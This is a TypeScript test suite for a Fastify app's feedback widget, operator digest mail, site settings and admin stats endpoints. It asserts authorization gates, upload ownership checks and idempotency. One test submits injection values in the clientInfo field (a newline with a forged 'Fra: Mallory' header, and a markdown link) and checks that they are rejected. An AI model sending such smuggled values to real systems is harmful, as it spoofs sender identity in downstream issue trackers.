import { createHash, randomUUID } from "node:crypto";
import type { FastifyInstance } from "fastify";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { config, resetConfig } from "../src/config.ts";
import {
  AudioTranscodeError,
  setAudioTranscoder,
} from "../src/modules/feedback/audio.ts";
import { readStoredFile } from "../src/modules/feedback/attachments.ts";
import { settleDirectFilings } from "../src/modules/feedback/direct-to-linear.ts";
import { HANDLERS, runFeedbackLinearSyncJob, SCHEDULES } from "../src/modules/notifications/jobs.ts";
import { runOperatorDigestJob } from "../src/modules/notifications/operator-digest.ts";
import {
  LinearError,
  setLinearClient,
  type LinearClient,
  type LinearIssue,
} from "../src/modules/feedback/linear.ts";
import {
  setTranscriptionClient,
  TranscriptionError,
} from "../src/modules/feedback/transcription.ts";
import { runMailJob } from "../src/modules/mail/index.ts";
import { QUEUES, setJobQueue } from "../src/modules/notifications/queue.ts";
import { startNotificationJobs, stopNotificationJobs } from "../src/modules/notifications/worker.ts";
import {
  canonicalStorageUrl,
  originalKey,
  uploadStore,
} from "../src/modules/uploads/store.ts";
import { MAX_FEEDBACK_IMAGE_UPLOADS } from "../src/schemas/feedback.ts";
import { buildServer } from "../src/server.ts";
import { withData } from "../src/data/context.ts";
import { userFeaturesRepo } from "../src/data/index.ts";
import {
  admin,
  closeFactories,
  restoreSiteSettings,
  createGroup,
  createMembership,
  createPost,
  createUser,
  uniq,
  type SeededGroup,
  type SeededUser,
  wireGroup,
} from "./factories.ts";
import { signIn } from "./groups-factories.ts";
import { insertSealedMessages } from "./dm-crypto-helpers.ts";
import { installMailOutbox, restoreMailOutbox, type MailOutbox } from "./mail-helpers.ts";
import { groupPath } from "../src/modules/groups/path.ts";

/**
 * `/admin/*` AND THE FEEDBACK WIDGET — spec §2.13 #124/#125/#126
 *
 * What this file pins beyond "the routes work":
 *
 *  1. RULING O-20, AND IT IS THE WHOLE REASON THIS DOMAIN TOUCHED `/admin`.
 *     `defineRoute`'s `staff` guard is `admin || moderator`;
 *     `app_is_platform_admin()` is `users.admin` alone, and every
 *     `app_admin_stat_*` function RAISES 42501 otherwise. A site MODERATOR
 *     therefore passed the guard and got a 500 out of a SECURITY DEFINER
 *     function while `buildMe` advertised `can.administerSite: true`.
 *     Asserted as a 403 — never a 500, and never a 200.
 *
 *  2. RULING O-20b. The triage list and the status transition are REAL, and
 *     the four outbound integrations are 501. Both halves are asserted,
 *     because "shaped and 501" is only honest if the 501 is reachable and
 *     gated: a non-admin must get 403 and not a 501 that would tell them the
 *     route is there.
 *
 *  3. THE ORDERING OF THE GATE AND THE BODY. A non-admin sending an invalid
 *     status must get 403, not `422`: the second both answers a question they
 *     were not entitled to ask and hides, in the log, that they reached the
 *     route at all.
 *
 *  4. DS5, WITH A CONSTRAINT BEHIND IT. A feedback attachment is a real
 *     foreign key now, so deleting a referenced upload is REFUSED by the
 *     database. A capability nothing enforces is what DS5 was.
 *
 *  5. §1.9's DECLARED CARVE-OUT, in BOTH halves: `meta.scope` on the wire and
 *     `x-theta-aggregate-scope` in the live OpenAPI document.
 */

let app: FastifyInstance;

let siteAdmin: SeededUser;
let siteModerator: SeededUser;
let reporter: SeededUser;
let otherUser: SeededUser;
let group: SeededGroup;
let statPostId: number;

const cookies: Record<string, string> = {};
const CLIENT = { "x-theta-client": "theta-test/1.0" };

const get = (url: string, user?: SeededUser) =>
  app.inject({
    method: "GET",
    url,
    ...(user ? { headers: { cookie: cookies[user.id]! } } : {}),
  });

const send = (
  method: "POST" | "PATCH" | "PUT",
  url: string,
  user: SeededUser | null,
  payload?: Record<string, unknown>,
  options: { idempotencyKey?: string | null } = {},
) =>
  app.inject({
    method,
    url,
    headers: {
      ...CLIENT,
      ...(user ? { cookie: cookies[user.id]! } : {}),
      ...(options.idempotencyKey === null
        ? {}
        : { "idempotency-key": options.idempotencyKey ?? randomUUID() }),
    },
    ...(payload === undefined ? {} : { payload: payload as object }),
  });

/** An upload row with an OWNER and a DECLARED SCOPE — §1.11's two conditions. */
async function seedUpload(input: {
  userId: number;
  scopeType?: string;
  scopeId?: number | null;
}): Promise<number> {
  const filename = `${uniq("fil")}.png`;
  const rows = await admin<{ id: number }[]>`
    INSERT INTO uploads (user_id, sha1, original_filename, url, extension,
                         filesize, scope_type, scope_id)
    VALUES (${input.userId}, ${uniq("sha")}, ${filename}, ${`/uploads/${filename}`},
            'png', 4242, ${input.scopeType ?? "feedback"}, ${input.scopeId ?? null})
    RETURNING id`;
  return Number(rows[0]!.id);
}

/**
 * The same, WITH ITS BYTES ON DISK at the canonical storage key.
 *
 * `seedUpload` above writes a row whose `url` names a key nothing ever stored,
 * which is all a §1.11 ownership check needs. The integrations need the file
 * itself: `POST …/linear-issue` re-hosts the screenshots in Linear's asset
 * store and `POST …/transcribe` feeds the memo to the transcoder, and neither
 * can be handed a media URL. So these tests exercise the real
 * `modules/uploads/store.ts` — a missing object is then a REAL missing object
 * and `502 mediaUnreadable` is a real code path, not a mock agreeing with
 * itself.
 */
async function seedStoredUpload(input: {
  userId: number;
  bytes?: Buffer;
  extension?: string;
  contentType?: string;
  filename?: string;
}): Promise<number> {
  const extension = input.extension ?? "png";
  const bytes = input.bytes ?? Buffer.from(`bytes-${uniq("b")}`, "utf8");
  const sha1 = createHash("sha1").update(bytes).update(uniq("salt")).digest("hex");
  const contentType = input.contentType ?? "image/png";

  await uploadStore().put(originalKey(sha1, extension), bytes, contentType);

  const rows = await admin<{ id: number }[]>`
    INSERT INTO uploads (user_id, sha1, original_filename, url, extension,
                         content_type, filesize, scope_type, scope_id)
    VALUES (${input.userId}, ${sha1},
            ${input.filename ?? `fil.${extension}`},
            ${canonicalStorageUrl({ sha1, extension })}, ${extension},
            ${contentType}, ${bytes.byteLength}, 'feedback', NULL)
    RETURNING id`;
  return Number(rows[0]!.id);
}

/** A feedback row with an EXACT `created_at`, for the keyset test. */
async function seedFeedback(input: {
  userId: number | null;
  message: string;
  createdAt: string;
  status?: "open" | "solved" | "ignored";
  linearIssueIdentifier?: string | null;
  voiceUrl?: string | null;
  imageUrls?: string[] | null;
  clientInfo?: string | null;
}): Promise<number> {
  const rows = await admin<{ id: number }[]>`
    INSERT INTO feedbacks (user_id, message, status, linear_issue_identifier,
                           voice_url, image_urls, client_info, created_at)
    VALUES (${input.userId}, ${input.message}, ${input.status ?? "open"},
            ${input.linearIssueIdentifier ?? null}, ${input.voiceUrl ?? null},
            ${input.imageUrls ?? null}, ${input.clientInfo ?? null},
            ${admin.unsafe(`timestamptz '${input.createdAt}'`)})
    RETURNING id`;
  return Number(rows[0]!.id);
}

beforeAll(async () => {
  app = await buildServer();
  await app.ready();

  siteAdmin = await createUser({ name: "Siteadmin", admin: true });
  siteModerator = await createUser({ name: "Sitemoderator" });
  reporter = await createUser({ name: "Rapportør" });
  otherUser = await createUser({ name: "En anden" });

  await admin`UPDATE users SET moderator = true WHERE id = ${siteModerator.id}`;

  group = await createGroup({ privacyLevel: "public_group", slug: uniq("stat") });
  await createMembership(reporter.id, group.id, { role: "member" });
  statPostId = await createPost({
    groupId: group.id,
    authorId: reporter.id,
    bodyRaw: "Et opslag der tæller med i statistikken",
  });

  for (const user of [siteAdmin, siteModerator, reporter, otherUser]) {
    cookies[user.id] = await signIn(user.id);
  }
});

afterAll(async () => {
  await app.close();
  await closeFactories();
});

// #124 — POST /feedback

describe("POST /api/v1/feedback", () => {
  it("records a submission with attachments and answers 201", async () => {
    const voice = await seedUpload({ userId: reporter.id });
    const image = await seedUpload({ userId: reporter.id });

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Knappen virker ikke",
      voiceUploadId: voice,
      imageUploadIds: [image],
    });

    expect(res.statusCode).toBe(201);
    const { data } = res.json();
    expect(data.message).toBe("Knappen virker ikke");
    expect(data.voiceUploadId).toBe(voice);
    expect(data.imageUploadIds).toEqual([image]);

    // The receipt is a RECEIPT: nothing a triaging admin sees is on it.
    expect(data).not.toHaveProperty("submittedByEmail");
    expect(data).not.toHaveProperty("status");

    const rows = await admin<{ voice_upload_id: string; n: string }[]>`
      SELECT f.voice_upload_id,
             (SELECT count(*)::text FROM feedback_uploads fu
               WHERE fu.feedback_id = f.id) AS n
        FROM feedbacks f WHERE f.id = ${data.id}`;
    expect(Number(rows[0]!.voice_upload_id)).toBe(voice);
    expect(Number(rows[0]!.n)).toBe(1);
  });

  /**
   * NO `Location`, AND THE TEST IS THE POINT RATHER THAN THE HEADER.
   *
   * The handler used to answer `Location: /api/v1/feedback/{id}`, an address
   * that is deliberately not routed — there is no `GET /feedback/{id}` because
   * reading a submission back is triage. A client following the header the
   * server gave it (which is exactly what the generated api-client's
   * create-then-follow pattern does) got a 404. Both halves are asserted here:
   * the header is gone, AND the address it named really does 404, so nobody
   * "fixes" this by putting the header back.
   */
  it("sets NO Location header, because the address it named is not routed", async () => {
    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Uden Location",
    });
    expect(res.statusCode).toBe(201);
    expect(res.headers.location).toBeUndefined();

    const id = res.json().data.id as number;
    const followed = await get(`/api/v1/feedback/${id}`, reporter);
    expect(followed.statusCode).toBe(404);
  });

  /**
   * `feedback_uploads` is `PRIMARY KEY (feedback_id, upload_id)`. Two rows for
   * one id collide, Postgres raises 23505, and nothing in the service maps
   * that code — so `[7,7]` was a 500 for the submitter. A picker that lets
   * somebody attach the same screenshot twice is not a malformed request; it
   * is the same ordered set with a repeat in it.
   */
  it("deduplicates a repeated imageUploadId instead of answering 500", async () => {
    const image = await seedUpload({ userId: reporter.id });
    const other = await seedUpload({ userId: reporter.id });

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Samme skærmbillede to gange",
      imageUploadIds: [image, other, image],
    });

    expect(res.statusCode).toBe(201);
    // The RECEIPT reports what was stored, in first-seen order — not the
    // request's list, or the response would claim three and store two.
    expect(res.json().data.imageUploadIds).toEqual([image, other]);

    const rows = await admin<{ upload_id: string; position: number }[]>`
      SELECT upload_id, position FROM feedback_uploads
       WHERE feedback_id = ${res.json().data.id} ORDER BY position`;
    expect(rows.map((r) => Number(r.upload_id))).toEqual([image, other]);
    expect(rows.map((r) => r.position)).toEqual([0, 1]);
  });

  /**
   * The dedup does not make the constraint optional: the SAME upload attached
   * to TWO submissions is a pair that has never been seen, and stays legal.
   */
  it("still allows one upload to be attached to two different submissions", async () => {
    const image = await seedUpload({ userId: reporter.id });
    const first = await send("POST", "/api/v1/feedback", reporter, {
      message: "Første",
      imageUploadIds: [image],
    });
    const second = await send("POST", "/api/v1/feedback", reporter, {
      message: "Anden",
      imageUploadIds: [image],
    });
    expect(first.statusCode).toBe(201);
    expect(second.statusCode).toBe(201);
    const rows = await admin<{ n: string }[]>`
      SELECT count(*)::text AS n FROM feedback_uploads WHERE upload_id = ${image}`;
    expect(Number(rows[0]!.n)).toBe(2);
  });

  /**
   * DS5, CLOSED WITH A CONSTRAINT AND NOT A CONVENTION. The reference has no
   * `ON DELETE` clause, so an orphan reaper that tried to remove a file a
   * submission points at is REFUSED by the database.
   */
  it("refuses to delete an upload a submission references", async () => {
    const voice = await seedUpload({ userId: reporter.id });
    const image = await seedUpload({ userId: reporter.id });
    await send("POST", "/api/v1/feedback", reporter, {
      message: "Med vedhæftninger",
      voiceUploadId: voice,
      imageUploadIds: [image],
    });

    await expect(
      admin`DELETE FROM uploads WHERE id = ${voice}`,
    ).rejects.toThrow(/foreign key|violates/i);
    await expect(
      admin`DELETE FROM uploads WHERE id = ${image}`,
    ).rejects.toThrow(/foreign key|violates/i);
  });

  /**
   * §1.11's OTHER HALF, and it was answering the opposite of the constraint.
   *
   * `GET /uploads/{id}` publishes `expiresUnusedAt` — the statement that a file
   * nothing references is reapable after 24 hours. `uploadsRepo.isReferenced`
   * enumerated eight tables and named neither `feedbacks.voice_upload_id` nor
   * `feedback_uploads.upload_id`, so a screenshot the database REFUSES to
   * delete (the test above proves it does) was advertised as expiring. Both
   * attachment kinds are checked, because they are two different foreign keys.
   */
  it("stops advertising a reaping window once a submission references the file", async () => {
    const voice = await seedUpload({ userId: reporter.id });
    const image = await seedUpload({ userId: reporter.id });

    for (const id of [voice, image]) {
      const before = await get(`/api/v1/uploads/${id}`, reporter);
      expect(before.statusCode).toBe(200);
      expect(before.json().data.expiresUnusedAt).not.toBeNull();
    }

    const created = await send("POST", "/api/v1/feedback", reporter, {
      message: "Med begge slags vedhæftning",
      voiceUploadId: voice,
      imageUploadIds: [image],
    });
    expect(created.statusCode).toBe(201);

    for (const id of [voice, image]) {
      const after = await get(`/api/v1/uploads/${id}`, reporter);
      expect(after.statusCode).toBe(200);
      expect(after.json().data.expiresUnusedAt).toBeNull();
    }
  });

  it("refuses an upload owned by somebody else, per field", async () => {
    const theirs = await seedUpload({ userId: otherUser.id });
    const mine = await seedUpload({ userId: reporter.id });

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Ikke min fil",
      imageUploadIds: [mine, theirs],
    });

    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("attachmentNotOwned");
    expect(res.json().error.fields).toHaveLength(1);
    expect(res.json().error.fields[0].path).toBe("imageUploadIds.1");
  });

  /**
   * §1.4 FIELD PATHS ADDRESS THE REQUEST DOCUMENT, and after the dedup this
   * one addressed a list the caller never sent. `[mine, mine, theirs]`
   * deduplicates to `[mine, theirs]`, so indexing the deduplicated array named
   * `imageUploadIds.1` — which in the body the client posted is the SECOND
   * `mine`, a perfectly good upload — while the offending id sits at index 2.
   * A client that highlights the field named by `path` marked the wrong
   * screenshot as rejected.
   *
   * The RECEIPT still reports the stored (deduplicated) list; that is the
   * right call and is asserted elsewhere in this file. It is the ERROR paths
   * that must stay in the caller's coordinates.
   */
  it("names the offending upload's position in the body the client sent, not in the deduplicated list", async () => {
    const theirs = await seedUpload({ userId: otherUser.id });
    const mine = await seedUpload({ userId: reporter.id });

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Dobbeltklik på vælgeren",
      imageUploadIds: [mine, mine, theirs],
    });

    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("attachmentNotOwned");
    expect(res.json().error.fields).toHaveLength(1);
    expect(res.json().error.fields[0].path).toBe("imageUploadIds.2");
  });

  it("refuses an upload minted for a different scope (§1.11)", async () => {
    const forAGroup = await seedUpload({
      userId: reporter.id,
      scopeType: "group",
      scopeId: group.id,
    });
    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Forkert scope",
      imageUploadIds: [forAGroup],
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("attachmentNotOwned");
  });

  it("accepts a `legacy`-scoped upload, which every migrated row is", async () => {
    const migrated = await seedUpload({ userId: reporter.id, scopeType: "legacy" });
    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Gammel fil",
      imageUploadIds: [migrated],
    });
    expect(res.statusCode).toBe(201);
  });

  it("refuses an unknown upload id without saying it is unknown", async () => {
    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Findes ikke",
      imageUploadIds: [987654321],
    });
    // The same answer as "belongs to somebody else": telling them apart would
    // make this an existence oracle for the upload table.
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("attachmentNotOwned");
  });

  it("refuses an empty submission", async () => {
    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "   ",
      imageUploadIds: [],
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("bodyEmpty");
  });

  it("refuses a clientInfo that is not one plain line — it lands in the Linear header (OSO-794)", async () => {
    for (const clientInfo of ["iOS 26\n**Fra:** Mallory (bruger 1)", "[klik](https://x.example)"]) {
      const res = await send("POST", "/api/v1/feedback", reporter, {
        message: "Noget at rette",
        clientInfo,
      });
      expect(res.statusCode).toBe(422);
      expect(res.json().error.fields[0].path).toBe("clientInfo");
    }
  });

  it("requires an Idempotency-Key and replays one", async () => {
    const missing = await send(
      "POST",
      "/api/v1/feedback",
      reporter,
      { message: "Uden nøgle" },
      { idempotencyKey: null },
    );
    expect(missing.statusCode).toBe(400);

    const key = randomUUID();
    const first = await send(
      "POST",
      "/api/v1/feedback",
      reporter,
      { message: "Kun én" },
      { idempotencyKey: key },
    );
    const replay = await send(
      "POST",
      "/api/v1/feedback",
      reporter,
      { message: "Kun én" },
      { idempotencyKey: key },
    );
    expect(replay.statusCode).toBe(201);
    expect(replay.json().data.id).toBe(first.json().data.id);
    expect(replay.json().meta.idempotentReplay).toBe(true);

    const rows = await admin<{ n: string }[]>`
      SELECT count(*)::text AS n FROM feedbacks WHERE message = 'Kun én'`;
    expect(Number(rows[0]!.n)).toBe(1);
  });

  it("refuses an anonymous caller with 401", async () => {
    const res = await send("POST", "/api/v1/feedback", null, { message: "Anonym" });
    expect(res.statusCode).toBe(401);
  });
});

// POST /feedback: the operator's morning mail

/**
 * FEEDBACK IS TOLD ONCE A DAY, NOT ON ARRIVAL.
 *
 * `POST /feedback` queues no mail; `theta.operator-digest` (weekdays 08:30)
 * sends one mail with everything since its last run. What would make that
 * mail useless is asserted first: staff testing the widget is left out, a
 * retried request is not listed twice, nothing is listed twice across runs,
 * and a run that cannot queue its mail loses nothing.
 *
 * The verification-request half is pinned in test/verification-required.test.ts.
 */
describe("POST /api/v1/feedback: the operator's morning mail", () => {
  const OPERATOR = "drift@theta.test";
  let outbox: MailOutbox;
  /**
   * RESTORED, NOT DELETED. The harness sets this to "" for the whole suite
   * (vitest.config.ts); `delete` would hand later files the CONFIG DEFAULT.
   */
  const configured = process.env.THETA_FEEDBACK_NOTIFY_TO;

  beforeAll(() => {
    outbox = installMailOutbox();
  });

  beforeEach(async () => {
    process.env.THETA_FEEDBACK_NOTIFY_TO = OPERATOR;
    resetConfig();
    // Every file shares one database: what other tests submitted is not ours.
    await admin`UPDATE feedbacks SET operator_alerted_at = now() WHERE operator_alerted_at IS NULL`;
    await admin`UPDATE verification_requests SET operator_alerted_at = now() WHERE operator_alerted_at IS NULL`;
    await admin`UPDATE content_reports SET operator_alerted_at = now() WHERE operator_alerted_at IS NULL`;
    await admin`UPDATE dm_reports SET operator_alerted_at = now() WHERE operator_alerted_at IS NULL AND category IS NOT NULL`;
    outbox.clear();
  });

  afterAll(() => {
    restoreMailOutbox();
    if (configured === undefined) delete process.env.THETA_FEEDBACK_NOTIFY_TO;
    else process.env.THETA_FEEDBACK_NOTIFY_TO = configured;
    resetConfig();
  });

  it("sends nothing on submission, and one mail with everything in the morning", async () => {
    const voice = await seedUpload({ userId: reporter.id });
    const image = await seedUpload({ userId: reporter.id });

    expect(
      (await send("POST", "/api/v1/feedback", reporter, {
        message: "Knappen virker ikke på min telefon",
        voiceUploadId: voice,
        imageUploadIds: [image],
      })).statusCode,
    ).toBe(201);
    const silent = await seedUpload({ userId: reporter.id });
    expect((await send("POST", "/api/v1/feedback", reporter, { voiceUploadId: silent })).statusCode).toBe(201);
    expect(outbox.all).toHaveLength(0);

    expect(await runOperatorDigestJob()).toEqual({ feedback: 2, verificationRequests: 0, illegalReports: 0, sent: true });
    const queued = outbox.ofKind("operator_digest");
    expect(queued).toHaveLength(1);
    expect(queued[0]!.to).toBe(OPERATOR);
    expect(queued[0]!.subject).toBe("Theta: 2 feedback");
    // Named so the operator knows who to answer without opening anything.
    expect(queued[0]!.text).toContain(reporter.email);
    expect(queued[0]!.text).toContain("Knappen virker ikke på min telefon");
    // Counted, not attached: the files sit behind internal-tier media URLs.
    expect(queued[0]!.text).toContain("Vedhæftet: en stemmebesked og 1 skærmbillede.");
    expect(queued[0]!.text).toContain("Ingen skrevet besked");
    expect(queued[0]!.text).toContain("/admin/feedback");
    // Answering goes through the reply route, which records that it happened.
    expect(queued[0]!.replyTo).toBeUndefined();

    // The next morning has nothing new, and says nothing.
    outbox.clear();
    expect(await runOperatorDigestJob()).toEqual({ feedback: 0, verificationRequests: 0, illegalReports: 0, sent: false });
    expect(outbox.all).toHaveLength(0);
  });

  it("leaves out staff submissions and feedback already closed", async () => {
    for (const staff of [siteAdmin, siteModerator]) {
      const res = await send("POST", "/api/v1/feedback", staff, { message: "Jeg prøver lige widgetten" });
      expect(res.statusCode).toBe(201);
    }
    const handled = await send("POST", "/api/v1/feedback", reporter, { message: "Allerede set" });
    await admin`UPDATE feedbacks SET status = 'ignored', closed_at = now() WHERE id = ${handled.json().data.id}`;

    expect(await runOperatorDigestJob()).toEqual({ feedback: 0, verificationRequests: 0, illegalReports: 0, sent: false });
    expect(outbox.all).toHaveLength(0);
    // Stamped all the same, so they are not considered again.
    const pending = await admin`SELECT 1 FROM feedbacks WHERE operator_alerted_at IS NULL`;
    expect(pending).toHaveLength(0);
  });

  it("lists an idempotent replay once", async () => {
    const key = randomUUID();
    const body = { message: "Sendt gennem en dårlig forbindelse" };
    const first = await send("POST", "/api/v1/feedback", reporter, body, { idempotencyKey: key });
    const replay = await send("POST", "/api/v1/feedback", reporter, body, { idempotencyKey: key });
    expect(replay.json().data.id).toBe(first.json().data.id);

    expect((await runOperatorDigestJob()).feedback).toBe(1);
  });

  /** Nowhere is a supported answer, and configuring it later sends no backlog. */
  it("sends nothing when no recipient is configured, and does not save it up", async () => {
    process.env.THETA_FEEDBACK_NOTIFY_TO = "";
    resetConfig();
    await send("POST", "/api/v1/feedback", reporter, { message: "Ingen modtager sat op" });
    expect((await runOperatorDigestJob()).sent).toBe(false);
    expect(outbox.all).toHaveLength(0);

    process.env.THETA_FEEDBACK_NOTIFY_TO = OPERATOR;
    resetConfig();
    expect((await runOperatorDigestJob()).feedback).toBe(0);
  });

  /**
   * THE STAMP AND THE MAIL ARE ONE TRANSACTION. A run whose mail cannot be
   * queued stamps nothing, so the retry (or the next morning) still has it.
   */
  it("keeps everything for the next run when the mail cannot be queued", async () => {
    await send("POST", "/api/v1/feedback", reporter, { message: "Køen er nede" });
    // `sendInTx` is how the real queue takes a job: written by the job's own
    // transaction, so its failure is the transaction's.
    const broken = {
      async send(): Promise<void> {
        throw new Error("queue is down");
      },
      async sendInTx(): Promise<void> {
        throw new Error("queue is down");
      },
      async sendMany(): Promise<void> {
        throw new Error("queue is down");
      },
    };
    setJobQueue(broken);
    try {
      await expect(runOperatorDigestJob()).rejects.toThrow("queue is down");
    } finally {
      setJobQueue(outbox.queue);
    }
    expect(await runOperatorDigestJob()).toMatchObject({ feedback: 1, sent: true });
    expect(outbox.ofKind("operator_digest")[0]!.text).toContain("Køen er nede");
  });

  it("is scheduled for weekday mornings at 08:30", () => {
    expect(SCHEDULES).toContainEqual({ queue: QUEUES.operatorDigest, cron: "30 8 * * 1-5" });
    expect(HANDLERS[QUEUES.operatorDigest]).toBeTypeOf("function");
  });
});

describe("site settings", () => {
  const url = "/api/v1/admin/settings";
  afterEach(restoreSiteSettings);

  it("requires a site admin for reads and writes", async () => {
    for (const user of [undefined, reporter, siteModerator]) {
      const status = user ? 403 : 401;
      expect((await get(url, user)).statusCode).toBe(status);
      expect((await send("PUT", url, user ?? null, { searchProvider: "shadow" })).statusCode).toBe(status);
    }
  });

  it("validates, saves and audits the provider", async () => {
    for (const body of [{ searchProvider: "other" }, { searchProvider: "shadow", extra: true }]) {
      expect((await send("PUT", url, siteAdmin, body)).statusCode).toBe(422);
    }
    expect((await get(url, siteAdmin)).json().data).toEqual({ searchProvider: "legacy" });
    const body = { searchProvider: "corpus" };
    expect((await send("PUT", url, siteAdmin, body)).json().data).toEqual(body);
    expect((await get(url, siteAdmin)).json().data).toEqual(body);
    expect(await admin`SELECT detail FROM security_events WHERE actor_id=${siteAdmin.id} AND kind='search_provider_set'`)
      .toEqual([{ detail: { ...body, userId: siteAdmin.id } }]);
  });
});

// #125 — GET /admin/stats

describe("GET /api/v1/admin/stats", () => {
  /**
   * DMs SENT (drizzle/0180): regular, published messages in a 1:1 or group DM.
   * Not a group's own chat, a system line, a deleted, unpublished, bot's or
   * imported message.
   */
  it("counts the direct messages people have sent", async () => {
    const dmCount = async () =>
      (await get("/api/v1/admin/stats", siteAdmin)).json().data.totals.dmMessageCount as number;
    // The chart's last day (today) counts the same messages (drizzle/0195).
    const dmToday = async () => {
      const activity = (await get("/api/v1/admin/stats", siteAdmin)).json().data.activity;
      return activity.at(-1).dmMessageCount as number;
    };
    const before = await dmCount();
    const beforeToday = await dmToday();

    const alice = await createUser({ name: "DM Alice" });
    const bot = await createUser({ name: "DM Bot", isBot: true });
    const [dm] = await admin<{ id: string }[]>`
      INSERT INTO conversations (created_by_id) VALUES (${alice.id}) RETURNING id`;
    await insertSealedMessages(Number(dm!.id), [
      { seq: 1, authorId: alice.id, bodyRaw: "Hej", bodyHtml: "<p>Hej</p>" },
      { seq: 2, authorId: alice.id, bodyRaw: "Er du der?", bodyHtml: "<p>Er du der?</p>" },
      { seq: 3, authorId: alice.id, kind: "system", actionCode: "renamed_conversation" },
      { seq: 4, authorId: alice.id, bodyRaw: "Slettet", bodyHtml: "<p>Slettet</p>", deletedAt: new Date() },
      { seq: 5, authorId: alice.id, bodyRaw: "Venter på video", bodyHtml: "<p>Venter på video</p>", publishedAt: null },
      { seq: 6, authorId: bot.id, bodyRaw: "Bip", bodyHtml: "<p>Bip</p>" },
    ]);
    const chatGroup = await createGroup({ name: uniq("DM-tal gruppechat") });
    const [chat] = await admin<{ id: string }[]>`
      INSERT INTO conversations (created_by_id, group_id)
      VALUES (${alice.id}, ${chatGroup.id}) RETURNING id`;
    await insertSealedMessages(Number(chat!.id), [
      { seq: 1, authorId: alice.id, bodyRaw: "I gruppens chat", bodyHtml: "<p>I gruppens chat</p>" },
    ]);

    // A message a Messenger import brought into the DM is not one sent on Theta.
    const [imp] = await admin<{ id: string }[]>`
      INSERT INTO messenger_imports (group_id, conversation_id, created_by_id, source, thread_key, title)
      VALUES (${chatGroup.id}, ${Number(dm!.id)}, ${alice.id}, 'facebook', ${uniq("tråd")}, 'Importeret')
      RETURNING id`;
    const [imported] = await insertSealedMessages(Number(dm!.id), [
      { seq: 7, authorId: alice.id, bodyRaw: "Fra Messenger", bodyHtml: "<p>Fra Messenger</p>" },
    ]);
    await admin`UPDATE messages SET import_id = ${Number(imp!.id)} WHERE id = ${imported!}`;

    expect((await dmCount()) - before).toBe(2);
    expect((await dmToday()) - beforeToday).toBe(2);
  });

  it("answers a platform admin with the dashboard", async () => {
    const res = await get("/api/v1/admin/stats", siteAdmin);
    expect(res.statusCode).toBe(200);

    const body = res.json();
    // §1.9's runtime half: these numbers are not numbers about the reader.
    expect(body.meta.scope).toBe("administrative");

    expect(body.data.totals.userCount).toBeGreaterThan(0);
    expect(body.data.totals.groupCount).toBeGreaterThan(0);
    // DS15: the windows the CODE used, and now published rather than guessed.
    expect(body.data.activityDays).toBe(30);
    expect(body.data.topDays).toBe(7);
    expect(body.data.activity.length).toBeGreaterThan(0);

    // drizzle/0195: each day carries the running total at its end. The last
    // day's is the figure on the card, and each day's total is the one before
    // it plus what that day added.
    const kinds = ["userCount", "groupCount", "postCount", "commentCount", "eventCount", "dmMessageCount"] as const;
    type Day = { date: string; totals: Record<string, number> } & Record<string, unknown>;
    const days = body.data.activity as Day[];
    const last = days.at(-1)!;
    for (const kind of kinds) {
      expect(last.totals[kind]).toBe(body.data.totals[kind]);
      for (let i = 1; i < days.length; i++) {
        expect(days[i]!.totals[kind]! - days[i - 1]!.totals[kind]!).toBe(days[i]![kind]);
      }
    }

    // D2: no Discourse in the vocabulary.
    expect(JSON.stringify(body.data)).not.toContain("category_id");
    expect(JSON.stringify(body.data)).not.toContain("topic_id");
    expect(JSON.stringify(body.data)).not.toContain("avatar_template");
    // O-21: no `username`, anywhere.
    expect(JSON.stringify(body.data)).not.toContain("username");

    const newest = body.data.newUsers[0];
    expect(newest.user.avatar).toHaveProperty("small");
    expect(newest.user).not.toHaveProperty("username");

    const active = body.data.mostActiveGroups.find(
      (row: { group: { id: number } }) => row.group.id === group.id,
    );
    expect(active.group).toEqual(wireGroup(group));
    expect(active.postCount).toBeGreaterThan(0);
    expect(active.coverImageUrl).toBeNull();

    // Kept for one deploy (OSO-939), so the web build mid-rollout still works.
    const top = body.data.mostActiveUsers[0];
    expect(top.user.avatar).toHaveProperty("small");
    const post = body.data.mostActivePosts[0];
    expect(post.group).toEqual(wireGroup(group));
    expect(post.permalink).toBe(groupPath(group.id, `/opslag/${post.postId}`));
  });

  it("lists the newest people and groups, newest first, leaving out placeholders, the unconfirmed and Skjult groups", async () => {
    const person = await createUser({ name: "Helt ny" });
    const unconfirmed = await createUser({ name: "Ikke bekræftet", active: false });
    const placeholder = await createUser({ name: "Inviteret", staged: true });
    const listed = await createGroup({ privacyLevel: "private_group", slug: uniq("ny") });
    const skjult = await createGroup({ privacyLevel: "secret_group", slug: uniq("skjult") });
    const cover = await seedStoredUpload({ userId: person.id });
    await admin`UPDATE groups SET cover_image_id = ${cover} WHERE id = ${listed.id}`;

    const data = (await get("/api/v1/admin/stats", siteAdmin)).json().data;

    const userIds = data.newUsers.map((row: { user: { id: number } }) => row.user.id);
    expect(userIds[0]).toBe(person.id);
    expect(userIds).not.toContain(unconfirmed.id);
    expect(userIds).not.toContain(placeholder.id);
    expect(data.newUsers[0].createdAt).toEqual(expect.any(String));
    expect(data.newGroups[0].group).toEqual(wireGroup(listed));
    expect(data.newGroups[0].coverImageUrl).toContain("/thumb");
    await admin`UPDATE groups SET cover_image_id = ${cover} WHERE id = ${group.id}`;
    const again = (await get("/api/v1/admin/stats", siteAdmin)).json().data;
    const active = again.mostActiveGroups.find(
      (row: { group: { id: number } }) => row.group.id === group.id,
    );
    expect(active.coverImageUrl).toContain("/thumb");
    await admin`UPDATE groups SET cover_image_id = NULL WHERE id = ${group.id}`;
    const ids = data.newGroups.map((row: { group: { id: number } }) => row.group.id);
    expect(ids).not.toContain(skjult.id);
  });

